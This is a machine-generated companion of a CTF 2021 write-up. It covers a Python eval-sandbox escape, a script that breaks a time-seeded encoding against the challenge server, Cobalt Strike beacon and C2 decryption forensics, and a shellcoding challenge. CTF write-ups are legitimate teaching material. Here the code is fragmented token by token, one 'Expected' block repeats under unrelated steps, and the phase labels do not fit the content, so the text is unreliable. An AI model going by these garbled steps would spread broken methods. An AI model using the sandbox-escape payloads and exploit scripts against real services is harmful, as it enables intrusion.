# Equinor CTF 2021

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D6184D2DD9B2857F`
> Repository: url/bootplug-io-461a44c9a3
> Original path: https://bootplug.io/posts/ctf/equinorctf/
> Source: https://bootplug.io/posts/ctf/equinorctf/
> License: not stated
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `memory_forensics`
**Platform:** Equinorctf.html
**Difficulty:** 

## Description

Author: null Description: I heard you needed a new calculator for your math course? Why buy a new one when you can just use my Calculator-as-a-Service instead! nc io.ept.gg 30046 We get a Python script to download: It looks like this is a calculator as a service. When you connect to the server you can do different math operations. This is done by executing the input you send as Python code. It uses eval to do so. It looks like this application block certain types of operations. It does so by compiling the input that we send in, and uses the dis module to get the instructions and opnames from the compiled code. You can for example don’t run any functions or methods, because it blocks all opna

## Concept

Author: null Description: I heard you needed a new calculator for your math course? Why buy a new one when you can just use my Calculator-as-a-Service instead! nc io.ept.gg 30046 We get a Python script to download: It looks like this is a calculator as a service. When you connect to the server you can do different math operations. This is done by executing the input you send as Python code. It uses eval to do so. It looks like this application block certain types of operations. It does so by compiling the input that we send in, and uses the dis module to get the instructions and opnames from the compiled code. You can for example don’t run any functions or methods, because it blocks all opna

## Objective

Reproduce the documented solution for Equinor CTF 2021 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 🔥 Kalk 🔥
- 🔥 Kalk 🔥 (command 2)
- 🔥 Kalk 🔥 (command 3)
- 🔥 Know your encoding 🔥

## Tools

netcat, python, file, volatility, wireshark

## Phases

### analysis: 🔥 Kalk 🔥

Author: null Description: I heard you needed a new calculator for your math course? Why buy a new one when you can just use my Calculator-as-a-Service instead! nc io.ept.gg 30046 We get a Python script to download: It looks like this is a calculator as a service. When you connect to the server you can do different math operations. This is done by executing the input you send as Python code. It uses eval to do so. It looks like this application block certain types of operations. It does so by com

```python
nc io
.
ept
.
gg 
30046

>
 math 

{}

>
 test 
=
 _

>
 test

{}
```

**Expected:** #!/usr/bin/env python3

import
 dis

import
 os

class
 
Math
(dict):

    
def
 __init__(self):

        self
.
e 
=
 
0

        self
.
pi 
=
 
0

def
 
kalk
(src, locals):

    
if
 
'='
 
in
 src:

        co 
=
 compile(src, 
"kalk"
, 
"single"
)

        
for
 opc 
in
 dis
.
get_instructions(co):

            
if
 opc
.
opname 
not
 
in
 [
'LOAD_NAME'
, 
'LOAD_CONST'
, 
'STORE_NAME'
, 
'STORE_ATTR'
, 
'RETURN_VALUE'
]:

                print(
"Bonk! >.. '
), locals)

    
if
 r 
is
 
not
 
None
:

       
...
>
 math

{}

>
 math 
=
 _

>
 math
.
__class__ 
=
 Math

### analysis: 🔥 Kalk 🔥 (command 2)

Author: null Description: I heard you needed a new calculator for your math course? Why buy a new one when you can just use my Calculator-as-a-Service instead! nc io.ept.gg 30046 We get a Python script to download: It looks like this is a calculator as a service. When you connect to the server you can do different math operations. This is done by executing the input you send as Python code. It uses eval to do so. It looks like this application block certain types of operations. It does so by com

```python
nc io
.
ept
.
gg 
30046

>
 math
.
__class__

>
 Math 
=
 _

>
 Math
```

**Expected:** #!/usr/bin/env python3

import
 dis

import
 os

class
 
Math
(dict):

    
def
 __init__(self):

        self
.
e 
=
 
0

        self
.
pi 
=
 
0

def
 
kalk
(src, locals):

    
if
 
'='
 
in
 src:

        co 
=
 compile(src, 
"kalk"
, 
"single"
)

        
for
 opc 
in
 dis
.
get_instructions(co):

            
if
 opc
.
opname 
not
 
in
 [
'LOAD_NAME'
, 
'LOAD_CONST'
, 
'STORE_NAME'
, 
'STORE_ATTR'
, 
'RETURN_VALUE'
]:

                print(
"Bonk! >.. '
), locals)

    
if
 r 
is
 
not
 
None
:

       
...
>
 math

{}

>
 math 
=
 _

>
 math
.
__class__ 
=
 Math

### analysis: 🔥 Kalk 🔥 (command 3)

Author: null Description: I heard you needed a new calculator for your math course? Why buy a new one when you can just use my Calculator-as-a-Service instead! nc io.ept.gg 30046 We get a Python script to download: It looks like this is a calculator as a service. When you connect to the server you can do different math operations. This is done by executing the input you send as Python code. It uses eval to do so. It looks like this application block certain types of operations. It does so by com

```python
>
 tease

>
 Math
.
__add__ 
=
 _
```

**Expected:** #!/usr/bin/env python3

import
 dis

import
 os

class
 
Math
(dict):

    
def
 __init__(self):

        self
.
e 
=
 
0

        self
.
pi 
=
 
0

def
 
kalk
(src, locals):

    
if
 
'='
 
in
 src:

        co 
=
 compile(src, 
"kalk"
, 
"single"
)

        
for
 opc 
in
 dis
.
get_instructions(co):

            
if
 opc
.
opname 
not
 
in
 [
'LOAD_NAME'
, 
'LOAD_CONST'
, 
'STORE_NAME'
, 
'STORE_ATTR'
, 
'RETURN_VALUE'
]:

                print(
"Bonk! >.. '
), locals)

    
if
 r 
is
 
not
 
None
:

       
...
>
 math

{}

>
 math 
=
 _

>
 math
.
__class__ 
=
 Math

### analysis: 🔥 Know your encoding 🔥

Author: zledge Description: Help us decode some very important words! You might be awarded a flag in the end nc io.ept.gg 30045 We are also provided with a file: Upon connecting we’re greeted with this: After answering we’re greeted with a challenge: 2021-10-31 18:20:50 - Decode the following: BgKMAwvTChm So let’s analyze the code: 1. chunks is explained with a docstring, so we can move on to special_encoding immediately 2. First it gets the current amount of seconds since 1. January 1970 also k

```python
from
 datetime 
import
 datetime

from
 random 
import
 Random

from
 time 
import
 time

def
 
chunks
(lst, n):

    
"""Yield successive n-sized chunks from lst."""

    
for
 i 
in
 range(
0
, len(lst), n):

        
yield
 lst[i:i 
+
 n]

ALPHABET 
=
 
'abcdefghijklmnopqrstuvwxyz+ABCDEFGHIJKLMNOPQRSTUVWXYZ/0123456789'

def
 
special_encoding
(word, count):

    b 
=
 Random()

    b
.
seed(int(time() 
*
 
1000
))

    
if
 count:

        a 
=
 
''
.
join(b
.
sample(ALPHABET,len(ALPHABET)))

    
else
:

        a 
=
 ALPHABET

    encoded 
=
 
''

    
for
 x 
in
 chunks(
""
.
join([bin(int(byte))
.
lstrip(
'0b'
)
.
zfill(
8
) 
for
 byte 
in
 word
.
encode(
"ascii"
)]), 
24
):

        y 
=
 list(chunks(x, 
6
))

        
for
 value 
in
 y:

            encoded 
+=
 a[int(value
.
ljust(
6
, 
"0"
), 
2
)]

    print(
f
"
{
datetime
.
fromtimestamp(int(time()))
}
 - Decode the following: 
{
encoded
}
"
, flush
=
True
)
```

**Expected:** Someone created an encoding scheme, and now we have trouble decoding the output. Can you help us out? You have 5 seconds per word. All words are lowercase ascii before encoding.
Are you ready?

### analysis: time() invoked twice

So a small detail that’s worth noticing is that the time() used to seed the random generator isn’t quite the same as the time presented to us. As time is invoked two times instead of being saved to a variable, this didn’t pose any problems for me. But could become a problem if the system is already stressed. So without further adieu, the solve script:

```python
from
 datetime 
import
 datetime

from
 pwn 
import
 remote, log

from
 random 
import
 Random

from
 Crypto.Util.number 
import
 long_to_bytes

from
 string 
import
 ascii_lowercase

ALPHABET 
=
 
'abcdefghijklmnopqrstuvwxyz+ABCDEFGHIJKLMNOPQRSTUVWXYZ/0123456789'

def
 
decode
(s, mapping):

    bs 
=
 
""
.
join([bin(mapping
.
index(c))
.
lstrip(
"0b"
)
.
zfill(
6
) 
for
 c 
in
 s])

    bs 
=
 bs[:(len(bs) 
//
 
8
) 
*
 
8
]

    
return
 long_to_bytes(int(bs, 
2
))

def
 
solve
(base_time, chall):

    
for
 drift 
in
 range(
1000
):

        tm 
=
 base_time 
*
 
1000
 
+
 drift

        b 
=
 Random()

        b
.
seed(tm)

        
for
 mapping 
in
 [
''
.
join(b
.
sample(ALPHABET, len(ALPHABET))), ALPHABET]:

            bts 
=
 decode(chall, mapping)

            
if
 all([chr(char) 
in
 ascii_lowercase 
for
 char 
in
 bts]):

                
return
 bts

    
else
:

        log
.
error(
"Couldn't find solution"
)

r 
=
 remote(
"io.ept.gg"
, 
30045
)

r
.
sendline(
b
"y"
)

r
.
recvline()

r
.
recvline()

for
 i 
in
 range(
100
):

    chal 
=
 r
.
recvline()
.
decode()

    dt 
=
 datetime
.
fromisoformat(chal
.
split(
" - "
)[
0
])
.
strftime(
"
%s
"
)

    server_time 
=
 int(dt) 
+
 
3600
  
# adjust to the same timezone as the server

    ans 
=
 solve(server_time, chal
.
split(
": "
)[
1
]
.
strip())

    print(ans)

    r
.
sendline(ans)

    
assert
 r
.
recvline() 
==
 
b
"Correct!
\n
"

r
.
interactive()
```

### exploitation: Extracting And Decoding Beacon Configuration

Opening the PCAP in Wireshark, we can easily filter on http and find the Cobalt Strike stager shellcode request and thus the beacon in tcp.stream eq 9. We export this payload to a file (ept_beacon). We use the updated 1768 tool to extract the configuration for the C2 beacon, note the process injection configuration. With this we also find 3 HTTP requests that were during the communication (TCP stream 117, 121, and 131). Wireshark filter: ip.addr == {target_ip} and http.request.uri matches "/subm

```bash
python 1768.py -r ept_beacon

File: ept_beacon

xorkey
(
chain
)
: 0xa6b02dff

length: 0x03fc0089

Config found: xorkey b
'.'
 0x00000000 0x000057cf

0x0001 payload type                     0x0001 0x0002
0
 windows-beacon_http-reverse_http

0x0002 port                             0x0001 0x0002
80

0x0003 sleeptime                        0x0002 0x0004
60000

0x0004 maxgetsize                       0x0002 0x0004
1048576

0x0005 jitter                           0x0001 0x0002
0

0x0006 maxdns                           0x0001 0x0002
255

0x0007 publickey                        0x0003 0x0100 30819f300d06092a864886f70d010101050003818d0030818902818100baaa6b1100ef88c737a50e0f9f86279487a3a838e7e1da5fb1fb1fbcc8b2361207756fa5cfd1fd2c86dc86e32ac73055e7c6da46d13beaa3bc171892fb62e4c90206aaa9c28cb4f9aefc752c9fbc3ae723ed070b0f1dd516b9f75cd4d58a6e61784040d4147ba9fe2c84b9df49e67311dc7999c83772fccab8b7eb78af293135020301000100000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000

0x0008 server,get-uri                   0x0003 0x0100
'{target_ip},/load'

0x0009 useragent                        0x0003 0x0080
'Mozilla/4.0 (compatible; MSIE 7.0; Windows NT 6.0)'

0x000a post-uri                         0x0003 0x0040
'/submit.php'

0x000b Malleable_C2_Instructions        0x0003 0x0100
'\x00\x00\x00\x04'

0x000c http_get_header                  0x0003 0x0100

  Cookie

0x000d http_post_header                 0x0003 0x0100

  &Content-Type: application/octet-stream

  id

0x000e SpawnTo                          0x0003 0x0010
'\x92~\x14ò»D\x08\x89e\x89\x92\x1f`ô&n'

0x001d spawnto_x86                      0x0003 0x0040
'%windir%\\syswow64\\rundll32.exe'

0x001e spawnto_x64                      0x0003 0x0040
'%windir%\\sysnative\\rundll32.exe'

0x000f pipename                         0x0003 0x0080
(
NULL ...
)

0x001f CryptoScheme                     0x0001 0x0002
0

0x0013 DNS_Idle                         0x0002 0x0004
0
 0.0.0.0

0x0014 DNS_Sleep                        0x0002 0x0004
0

0x001a get-verb                         0x0003 0x0010
'GET'

0x001b post-verb                        0x0003 0x0010
'POST'

0x001c HttpPostChunk                    0x0002 0x0004
0

0x0025 license-id                       0x0002 0x0004
885300606

0x0026 bStageCleanup                    0x0001 0x0002
0

0x0027 bCFGCaution                      0x0001 0x0002
0

0x0036 HostHeader                       0x0003 0x0080
(
NULL ...
)

0x0032 UsesCookies                      0x0001 0x0002
1

0x0023 proxy_type                       0x0001 0x0002
2
 IE settings

0x003a                                  0x0003 0x0080
'\x00\x04'

0x0039                                  0x0003 0x0080
'\x00\x04'

0x0037                                  0x0001 0x0002
0

0x0028 killdate                         0x0002 0x0004
0

0x0029 textSectionEnd                   0x0002 0x0004
0

0x002b process-in
```

**Expected:** GET
 /stE1 
HTTP
/
1.1

User-Agent
:
 
Mozilla/5.0 (compatible; MSIE 9.0; Windows NT 6.1; WOW64; Trident/5.0; LBBROWSER)

Host
:
 
{target_ip}

Connection
:
 
Keep-Alive

Cache-Control
:
 
no-cache

HTTP/1.1 200 OK

Date: Mon, 25 Oct 2021 07:12:52 GMT

Content-Type: application/octet-stream

Content-Length: 261191

--- snip ---
...
& ls ./streams

117.hex  121.hex  131.hex

$ cat 117.hex

000000403c328a67f95f9f2f4d2ed72853369bc476eff4234d932a569a3d22d852dc453e7c22d12f6bc461f2adca8c448a85c5b26204522c2fe327af7d608acc27e4333f
...
Cookie: dhJBx9uy37Z1YC4YF/ePAKIiFj9mkS7hsd0hwK3DO0vPAkwB/cziZXYPaVJiPFuJlzpLZZKM0Dbi9XwF3bHR76vyPhVKBaRN975ISSNxIjLGNvl6598X2Nop/noEA2ZIo+KWqXC6uRwIPh4EWdI4wlitNy63ye8clGZwbAZAhMY=

### exfiltration: Dump Memory Of The Infected Process

We need to find the process where the beacon was injected, we know that it uses rundll32.exe to inject into a process (spawnto from the beacon configuration), we also note the process injection flag (PAGE_EXECUTE_READWRITE) . To analyze the memory dump, we use the Volatility memory forensics framework. We also know from the challenge description that the provided memory dump was taken from a machine running Windows 10 x64 Build 19043.1237, the closest matching profile for this in Volatility is W

```bash
vol -f LA-FLAMA-BLANCA-20211025-071559.raw --profile Win10x64_19041 malfind
```

**Expected:** Process: svchost.exe Pid: 3452 Address: 0x720000
Vad Tag: VadS Protection: PAGE_EXECUTE_READWRITE
Flags: PrivateMemory: 1, Protection: 6

0x0000000000720000  00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00   ................
0x0000000000720010  00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00   ................
0x0000000000720020  00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00   ................
0x0000000000720030  00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00   ................

0x0000000000720000 0000             ADD [EAX], AL
0x0000000000720002 0000             ADD [EAX], AL
0x0000000000720004 0000             ADD [EAX], AL
0x0000000000720006 0000             ADD [EAX], AL
0x0000000000720008 0000             ADD [EAX], AL
0x000000000072000a 0000             ADD [EAX], AL
0x000000000072000c 0000             ADD [EAX], AL
0x000000000072000e 0000             ADD [EAX], AL
0x0000000000720010 0000             ADD [EAX], AL
0x0000000000720012 0000             ADD [EAX], AL
0x00000000007
...
Process: smartscreen.ex Pid: 5576 Address: 0x2491b920000
Vad Tag: VadS Protection: PAGE_EXECUTE_READWRITE
Flags: PrivateMemory: 1, Protection: 6

0x000002491b920000  48 89 54 24 10 48 89 4c 24 08

### exfiltration: Dump Memory Of The Infected Process (command 2)

We need to find the process where the beacon was injected, we know that it uses rundll32.exe to inject into a process (spawnto from the beacon configuration), we also note the process injection flag (PAGE_EXECUTE_READWRITE) . To analyze the memory dump, we use the Volatility memory forensics framework. We also know from the challenge description that the provided memory dump was taken from a machine running Windows 10 x64 Build 19043.1237, the closest matching profile for this in Volatility is W

```bash
vol -f LA-FLAMA-BLANCA-20211025-071559.raw --profile Win10x64_19041 memdump -D ./memdumps -p
3452

vol -f LA-FLAMA-BLANCA-20211025-071559.raw --profile Win10x64_19041 memdump -D ./memdumps -p
5576

ls ./memdumps

3452.dmp  5576.dmp
```

**Expected:** Process: svchost.exe Pid: 3452 Address: 0x720000
Vad Tag: VadS Protection: PAGE_EXECUTE_READWRITE
Flags: PrivateMemory: 1, Protection: 6

0x0000000000720000  00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00   ................
0x0000000000720010  00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00   ................
0x0000000000720020  00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00   ................
0x0000000000720030  00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00   ................

0x0000000000720000 0000             ADD [EAX], AL
0x0000000000720002 0000             ADD [EAX], AL
0x0000000000720004 0000             ADD [EAX], AL
0x0000000000720006 0000             ADD [EAX], AL
0x0000000000720008 0000             ADD [EAX], AL
0x000000000072000a 0000             ADD [EAX], AL
0x000000000072000c 0000             ADD [EAX], AL
0x000000000072000e 0000             ADD [EAX], AL
0x0000000000720010 0000             ADD [EAX], AL
0x0000000000720012 0000             ADD [EAX], AL
0x00000000007
...
Process: smartscreen.ex Pid: 5576 Address: 0x2491b920000
Vad Tag: VadS Protection: PAGE_EXECUTE_READWRITE
Flags: PrivateMemory: 1, Protection: 6

0x000002491b920000  48 89 54 24 10 48 89 4c 24 08

### exfiltration: Extract Keys

By using cs-extract-key.py we can easily parse these memory dumps and extract the AES keys within them (if they exist). The script will not be able to find any keys if you run it as-is, Didier notes this in his post: This method does not always work: the metadata is overwritten after some time, so the process dump needs to be taken quickly after the beacon is started. And there are also cases were this metadata can not be found (I suspect this is version bound). The tools includes an options to

```bash
python cs-extract-key.py -c 000000403c328a67f95f9f2f4d2ed72853369bc476eff4234d932a569a3d22d852dc453e7c22d12f6bc461f2adca8c448a85c5b26204522c2fe327af7d608acc27e4333f ./memdumps/3452.dmp

File: ./memdumps/3452.dmp

AES key position: 0x0002a440

AES Key:  f55fdb402eb483720fe7ca64f1a8a4cf

HMAC key position: 0x0002a450

HMAC Key: ad5584fe824cad1d6b839860c88df785
```

**Expected:** output, most likely due to the callback being messed up.

### exploitation: Decrypt C2 Communication

The final step is to use these extracted keys to decrypt the C2 communication. This is easily done by using the tool (cs-parse-http-traffic.py) we found earlier. With the Wireshark filter we created earlier we can be sure to only attempt to decrypt the encrypted payloads. After letting the script run for a bit, we finally see the flag in the last decrypted payload (Packet number: 156656). Flag: <REDACTED_FLAG>

```bash
python cs-parse-http-traffic.py -k ad5584fe824cad1d6b839860c88df785:f55fdb402eb483720fe7ca64f1a8a4cf -Y
'ip.addr == {target_ip} and http.request.uri matches "/submit.php*"'
 LA-FLAMA-BLANCA-20211025-071559.pcap

Packet number:
143669

HTTP request

http://{target_ip}/submit.php?id
=
1011624348

Counter:
2

Callback:
30
 UNKNOWN

la-flama-blanca
\k
ennyp

Extra packet data: b
''

Packet number:
156050

HTTP request

http://{target_ip}/submit.php?id
=
1011624348

Counter:
3

Callback:
30
 UNKNOWN

User name                    KennyP

Full Name

Comment

User
's comment

Country/region code          000 (System Default)

Account active               Yes

Account expires              Never

Password last set            9/29/2021 2:15:34 AM

Password expires             Never

Password changeable          9/29/2021 2:15:34 AM

Password required            No

User may change password     Yes

Workstations allowed         All

Logon script

User profile

Home directory

Last logon                   10/25/2021 12:12:52 AM

Logon hours allowed          All

Local Group Memberships      *Administrators       *Users

Global Group memberships     *None

The command completed successfully.

Extra packet data: b''

Packet number: 156656

HTTP request

http://{target_ip}/submit.php?id=1011624348

Counter: 4

Callback: 0 UNKNOWN

----------------------------------------------------------------------------------------------------

flag                     <REDACTED_FLAG>

Modern\

SystemShared\

TIP\

----------------------------------------------------------------------------------------------------

Extra packet data: b'
'
```

### exploitation: 🔥 Shellcoding 0x05 🔥

As the description says, in this challenge the flag is hidden inside 1 out of 200 randomly named files. Moreover, the shellcode is limited to 70 bytes, and the entire directory of random files is regenerated every minute. Syscalls are also severely restricted, to not let us do anything fancy like 2-stage payloads or creating more space. The file randomization is done through a Python script, which is using the insecure random module to figure out the names. Exploiting this is a harder problem th

```python
This one is a bit different from the others. The flag is in one of 200 files that are randomly created in /opt/flag/. You need to find and print the flag. The files are recreated every minute using the script generateFiles.py which is attached.

I've also disabled execv and fork syscalls using seccomp. GL HF! :)
```

**Expected:** open("/opt/flag")
lseek(fd) to skip "." and "..""
getdents(fd)
open(file)
sendfile(fd)

### exploitation: 🔥 Shellcoding 0x05 🔥 (command 2)

As the description says, in this challenge the flag is hidden inside 1 out of 200 randomly named files. Moreover, the shellcode is limited to 70 bytes, and the entire directory of random files is regenerated every minute. Syscalls are also severely restricted, to not let us do anything fancy like 2-stage payloads or creating more space. The file randomization is done through a Python script, which is using the insecure random module to figure out the names. Exploiting this is a harder problem th

```c
void
 
disableSyscalls
() {

    scmp_filter_ctx ctx;

    ctx 
=
 
seccomp_init
(SCMP_ACT_ALLOW);

    
seccomp_rule_add
(ctx, SCMP_ACT_KILL, 
SCMP_SYS
(execveat), 
0
);

    
seccomp_rule_add
(ctx, SCMP_ACT_KILL, 
SCMP_SYS
(execve), 
0
);

    
seccomp_rule_add
(ctx, SCMP_ACT_KILL, 
SCMP_SYS
(fork), 
0
);

    
seccomp_rule_add
(ctx, SCMP_ACT_KILL, 
SCMP_SYS
(vfork), 
0
);

    
seccomp_rule_add
(ctx, SCMP_ACT_KILL, 
SCMP_SYS
(mprotect), 
0
);

    
seccomp_rule_add
(ctx, SCMP_ACT_KILL, 
SCMP_SYS
(mmap), 
0
);

    
seccomp_rule_add
(ctx, SCMP_ACT_KILL, 
SCMP_SYS
(brk), 
0
);

    
seccomp_rule_add
(ctx, SCMP_ACT_KILL, 
SCMP_SYS
(munmap), 
0
);

    
seccomp_rule_add
(ctx, SCMP_ACT_KILL, 
SCMP_SYS
(mremap), 
0
);

    
seccomp_load
(ctx);

}
```

**Expected:** open("/opt/flag")
lseek(fd) to skip "." and "..""
getdents(fd)
open(file)
sendfile(fd)

## Source

- Repository: `url/bootplug-io-461a44c9a3`
- Path: `https://bootplug.io/posts/ctf/equinorctf/`
- Commit: ``
- URL: https://bootplug.io/posts/ctf/equinorctf/

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
